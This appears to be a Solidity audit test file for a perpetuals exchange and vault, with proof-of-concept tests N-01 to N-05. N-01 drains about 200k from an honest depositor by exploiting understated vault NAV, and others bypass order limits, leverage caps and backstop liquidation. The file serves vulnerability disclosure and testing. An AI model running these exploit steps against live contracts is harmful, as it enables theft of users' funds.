// SPDX-License-Identifier: UNLICENSED
pragma solidity 0.8.27;

import "../perps/PerpManagerTestBase.sol";
import {BookLib} from "../../contracts/perps/types/Book.sol";

contract NexusGTE is PerpManagerTestBase {
    using FixedPointMathLib for uint256;

    function _maker(address who, bytes32 asset, uint256 sub, Side side, uint256 price, uint256 amount)
        internal
        returns (uint256 id)
    {
        PlaceOrderArgs memory a = PlaceOrderArgs({
            subaccount: sub,
            asset: asset,
            side: side,
            limitPrice: price,
            amount: amount,
            baseDenominated: true,
            tif: TiF.MOC,
            expiryTime: 0,
            clientOrderId: 0,
            reduceOnly: false
        });
        vm.prank(who);
        id = perpManager.placeOrder(who, a).orderId;
    }

    /*//////////////////////////////////////////////////////////////
      N-01: GTL NAV ignores collateral locked in resting orders of
      markets where the subaccount has no open position
    //////////////////////////////////////////////////////////////*/
    function test_N01_GTL_NAV_ignores_orderbook_collateral() external {
        // honest LP (jb) deposits 1,000,000 into GTL
        vm.prank(jb);
        gtl.deposit(1_000_000e18, jb);

        // GTL operator moves the idle USDC into PerpManager free collateral
        vm.prank(address(gtl));
        perpManager.deposit(address(gtl), 1_000_000e18);

        uint256 navBefore = gtl.totalAssets();
        assertApproxEqAbs(navBefore, 1_000_000e18, 1);

        // GTL quotes a bid on ETH (no ETH position) -> 400k collateral locked in the book (1x leverage)
        uint256 orderId = _maker(address(gtl), ETH, 1, Side.BUY, 4000e18, 100e18);
        assertEq(perpManager.getFreeCollateralBalance(address(gtl)), 600_000e18);
        assertEq(perpManager.getOrderbookNotional(ETH, address(gtl), 1), 400_000e18);

        // the locked collateral is not part of totalAssets()
        uint256 navDuring = gtl.totalAssets();
        emit log_named_uint("GTL NAV before order", navBefore);
        emit log_named_uint("GTL NAV with resting order", navDuring);
        assertApproxEqAbs(navDuring, 600_000e18, 1, "400k of collateral vanished from NAV");

        // attacker (rite) deposits 600k while NAV is understated
        vm.prank(rite);
        uint256 attackerShares = gtl.deposit(600_000e18, rite);

        // order gets cancelled (or filled) -> collateral comes back
        uint256[] memory ids = new uint256[](1);
        ids[0] = orderId;
        vm.prank(address(gtl));
        perpManager.cancelLimitOrders(ETH, address(gtl), 1, ids);

        uint256 attackerValue = gtl.convertToAssets(attackerShares);
        uint256 victimValue = gtl.convertToAssets(gtl.balanceOf(jb));
        emit log_named_uint("attacker deposited", 600_000e18);
        emit log_named_uint("attacker value after", attackerValue);
        emit log_named_uint("victim value after (deposited 1,000,000)", victimValue);

        assertGt(attackerValue, 790_000e18, "attacker gains ~200k");
        assertLt(victimValue, 810_000e18, "victim lost ~200k");

        // attacker realises the gain through the withdrawal queue
        vm.prank(rite);
        gtl.queueWithdrawal(attackerShares);
        vm.prank(address(gtl));
        perpManager.withdraw(address(gtl), 1_000_000e18);
        uint256 balBefore = usdc.balanceOf(rite);
        vm.prank(admin);
        gtl.processWithdrawals(1);
        uint256 received = usdc.balanceOf(rite) - balBefore;
        emit log_named_uint("attacker received", received);
        assertGt(received, 790_000e18);
    }

    /*//////////////////////////////////////////////////////////////
      N-02: maxLimitsPerTx bypass, counter is global per tx and the
      check uses == instead of >=
    //////////////////////////////////////////////////////////////*/
    function test_N02_maxLimitsPerTx_control() external {
        vm.prank(admin);
        perpManager.setMaxLimitsPerTx(BTC, 2);
        // place 2 bids on BTC, third reverts
        _maker(rite, BTC, 1, Side.BUY, 90_000e18, 0.001e18);
        _maker(rite, BTC, 1, Side.BUY, 90_000e18, 0.001e18);
        PlaceOrderArgs memory a = PlaceOrderArgs({
            subaccount: 1,
            asset: BTC,
            side: Side.BUY,
            limitPrice: 90_000e18,
            amount: 0.001e18,
            baseDenominated: true,
            tif: TiF.MOC,
            expiryTime: 0,
            clientOrderId: 0,
            reduceOnly: false
        });
        vm.prank(rite);
        vm.expectRevert(BookLib.LimitsPlacedExceedsMaxThisTx.selector);
        perpManager.placeOrder(rite, a);
    }

    function test_N02_maxLimitsPerTx_bypass() external {
        vm.prank(admin);
        perpManager.setMaxLimitsPerTx(BTC, 2);
        // 3 limit orders on ETH first (ETH limit is 40) -> transient counter = 3
        for (uint256 i; i < 3; ++i) _maker(rite, ETH, 1, Side.BUY, 3000e18, 0.001e18);
        // now BTC's limit of 2 is never hit: counter is 3,4,5... and the check is ==
        for (uint256 i; i < 30; ++i) _maker(rite, BTC, 1, Side.BUY, 90_000e18, 0.001e18);
        assertEq(perpManager.getNumBids(BTC), 30, "30 BTC limit orders in one tx with maxLimitsPerTx = 2");
    }

    /*//////////////////////////////////////////////////////////////
      N-03: backstop liquidation reverts (div by 0) when the backstop
      fillers have no liquidator points
    //////////////////////////////////////////////////////////////*/
    function _setupBackstop() internal {
        vm.startPrank(admin);
        perpManager.insuranceFundDeposit(1_000_000e18);
        vm.stopPrank();

        vm.prank(rite);
        perpManager.setPositionLeverage(ETH, rite, 1, 50e18);
        // rite opens 10 ETH long at 4000 with 50x (margin 800)
        _placeTrade({asset: ETH, taker: rite, maker: jb, price: 4000e18, amount: 10e18, side: Side.BUY, subaccount: 1});

        // price drops: equity = 800 - 750 = 50 < maintenance/3 (~130)
        vm.prank(admin);
        perpManager.mockSetMarkPrice(ETH, 3925e18);
        assertTrue(perpManager.isLiquidatableBackstop(rite, 1));

        // a backstop maker without liquidator points posts the bid on the backstop book
        vm.prank(nate);
        perpManager.deposit(nate, 100_000e18);
        PlaceOrderArgs memory a = PlaceOrderArgs({
            subaccount: 1,
            asset: ETH,
            side: Side.BUY,
            limitPrice: 3925e18,
            amount: 10e18,
            baseDenominated: true,
            tif: TiF.MOC,
            expiryTime: 0,
            clientOrderId: 0,
            reduceOnly: false
        });
        vm.prank(nate);
        perpManager.postLimitOrderBackstop(nate, a);
    }

    function test_N03_backstop_reverts_without_points() external {
        _setupBackstop();
        vm.prank(admin);
        vm.expectRevert(FixedPointMathLib.FullMulDivFailed.selector);
        perpManager.backstopLiquidate(ETH, rite, 1);
        // position is still open and keeps accruing losses
        assertEq(perpManager.getPosition(ETH, rite, 1).amount, 10e18);
    }

    function test_N03_backstop_works_with_points_control() external {
        _setupBackstop();
        vm.prank(admin);
        perpManager.setLiquidatorPoints(nate, 1);
        vm.prank(admin);
        perpManager.backstopLiquidate(ETH, rite, 1);
        assertEq(perpManager.getPosition(ETH, rite, 1).amount, 0);
    }

    /*//////////////////////////////////////////////////////////////
      N-04: lowering maxOpenLeverage is not enforced on new exposure
      opened by accounts whose stored leverage is above the new cap
    //////////////////////////////////////////////////////////////*/
    function test_N04_max_leverage_cut_not_enforced() external {
        // rite pre-sets 50x while it is allowed
        vm.prank(rite);
        perpManager.setPositionLeverage(ETH, rite, 1, 50e18);

        // risk team cuts ETH max leverage to 5x
        vm.prank(admin);
        perpManager.setMaxLeverage(ETH, 5e18);

        // a fresh account can no longer use >5x
        vm.prank(jb);
        vm.expectRevert();
        perpManager.setPositionLeverage(ETH, jb, 1, 50e18);

        // but rite opens a brand new 100 ETH position at 50x (2% margin) after the cut
        uint256 freeBefore = perpManager.getFreeCollateralBalance(rite);
        _maker(jb, ETH, 2, Side.SELL, 4000e18, 100e18);
        PlaceOrderArgs memory a = PlaceOrderArgs({
            subaccount: 1,
            asset: ETH,
            side: Side.BUY,
            limitPrice: 4000e18,
            amount: 100e18,
            baseDenominated: true,
            tif: TiF.IOC,
            expiryTime: 0,
            clientOrderId: 0,
            reduceOnly: false
        });
        vm.prank(rite);
        perpManager.placeOrder(rite, a);

        Position memory p = perpManager.getPosition(ETH, rite, 1);
        assertEq(p.amount, 100e18);
        assertEq(p.leverage, 50e18, "position runs at 50x although max is 5x");
        int256 margin = perpManager.getMarginBalance(rite, 1);
        emit log_named_int("margin posted for 400k notional", margin);
        assertApproxEqAbs(margin, 8000e18, 100e18, "only ~2% margin posted instead of 20%");
        assertLt(freeBefore - perpManager.getFreeCollateralBalance(rite), 9000e18);
    }

    /*//////////////////////////////////////////////////////////////
      N-05: mark price component p1 uses |fundingRate|, so it is
      always >= index even when funding is negative
    //////////////////////////////////////////////////////////////*/
    function _p1FromLogs() internal returns (uint256 p1) {
        Vm.Log[] memory logs = vm.getRecordedLogs();
        bytes32 sig = keccak256("MarkPriceUpdated(bytes32,uint256,uint256,uint256,uint256,uint256)");
        for (uint256 i; i < logs.length; ++i) {
            if (logs[i].topics[0] == sig) {
                (, p1,,,) = abi.decode(logs[i].data, (uint256, uint256, uint256, uint256, uint256));
            }
        }
    }

    function test_N05_p1_ignores_funding_sign() external {
        // book trades well below index -> mark < index -> negative funding
        _maker(rite, ETH, 1, Side.BUY, 3000e18, 10e18);
        _maker(jb, ETH, 1, Side.SELL, 3100e18, 10e18);

        vm.startPrank(admin);
        perpManager.setMarkPrice(ETH, 4000e18);
        vm.warp(block.timestamp + 1 hours);
        perpManager.setMarkPrice(ETH, 4000e18);
        perpManager.settleFunding(ETH);
        vm.stopPrank();

        int256 rate = perpManager.getFundingRate(ETH);
        emit log_named_int("funding rate (negative = shorts pay longs)", rate);
        assertLt(rate, 0);

        vm.warp(block.timestamp + 30 minutes);
        vm.recordLogs();
        vm.prank(admin);
        perpManager.setMarkPrice(ETH, 4000e18);
        uint256 p1 = _p1FromLogs();
        emit log_named_uint("p1 (should be index*(1+rate*t) < 4000)", p1);
        assertGt(p1, 4000e18, "p1 is pushed ABOVE index although funding is negative");
        assertEq(p1, 4080e18); // index * (1 + 0.02 * 30m/30m reset interval); signed formula gives 3920
    }
}
